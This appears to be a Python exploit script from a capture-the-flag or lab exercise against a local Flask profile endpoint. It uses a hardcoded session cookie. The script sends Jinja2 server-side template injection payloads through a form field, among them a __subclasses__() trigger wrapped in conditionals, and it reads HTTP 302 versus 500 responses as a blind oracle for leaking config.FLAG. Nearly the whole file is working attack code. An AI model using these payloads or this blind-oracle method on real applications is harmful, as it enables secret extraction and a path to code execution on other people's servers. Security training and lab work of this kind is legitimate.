import requests

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

def get_status(payload):
    data = BASE_DATA.copy()
    data["name"] = payload
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code
    except Exception as e:
        print(f"[!] Error: {e}")
        return None

TRIGGER = "{{''.__class__.__mro__[1].__subclasses__()}}"

tests = [
    # Baseline safe outputs
    ("safe_empty", ""),
    ("safe_plain", "hello"),
    ("safe_expr", "{{7*7}}"),
    ("safe_if_true_output", "{% if 1==1 %}ok{% endif %}"),
    ("safe_if_false_output", "{% if 1==2 %}ok{% endif %}"),
    
    # Trigger alone (no if wrapper)
    ("trigger_alone", TRIGGER),
    
    # Trigger inside if-true
    ("if_true_trigger", "{% if 1==1 %}" + TRIGGER + "{% endif %}"),
    
    # Trigger inside if-false  
    ("if_false_trigger", "{% if 1==2 %}" + TRIGGER + "{% endif %}"),
    
    # Safe output inside if-true with trigger in else
    ("if_true_safe_else_trigger", "{% if 1==1 %}ok{% else %}" + TRIGGER + "{% endif %}"),
    
    # Trigger in if-true, safe in else
    ("if_true_trigger_else_safe", "{% if 1==1 %}" + TRIGGER + "{% else %}ok{% endif %}"),
    
    # Safe in if-false, trigger in else
    ("if_false_safe_else_trigger", "{% if 1==2 %}ok{% else %}" + TRIGGER + "{% endif %}"),
    
    # Trigger in if-false, safe in else  
    ("if_false_trigger_else_safe", "{% if 1==2 %}" + TRIGGER + "{% else %}ok{% endif %}"),
    
    # Expression error triggers
    ("expr_error_div_zero", "{{1//0}}"),
    ("expr_error_type", "{{'a'*'b'}}"),
    ("expr_error_attr", "{{undefined_xyz.abc}}"),
    
    # Conditional expression error
    ("if_true_expr_error", "{% if 1==1 %}{{1//0}}{% endif %}"),
    ("if_false_expr_error", "{% if 1==2 %}{{1//0}}{% endif %}"),
    
    # String comparison (safe condition)
    ("str_cmp_true", "{% if 'a'=='a' %}ok{% endif %}"),
    ("str_cmp_false", "{% if 'a'=='b' %}ok{% endif %}"),
    
    # config.FLAG access patterns
    ("config_flag_if_true", "{% if config.FLAG %}ok{% endif %}"),
    ("config_flag_if_trigger", "{% if config.FLAG %}" + TRIGGER + "{% endif %}"),
    ("config_flag_index_0", "{% if config.FLAG[0] %}ok{% endif %}"),
]

print("=" * 70)
print(f"{'Test Name':<35} {'Status':>6}")
print("=" * 70)

for name, payload in tests:
    status = get_status(payload)
    marker = ""
    if status == 500:
        marker = " <-- ERROR"
    elif status == 302:
        marker = " <-- OK"
    print(f"{name:<35} {status:>6}{marker}")

print("=" * 70)
print("\n[*] Analysis:")
print("Look for pairs where the ONLY difference is the condition,")
print("and the status codes differ (one 302, one 500).")
print("That pair is your blind primitive.")
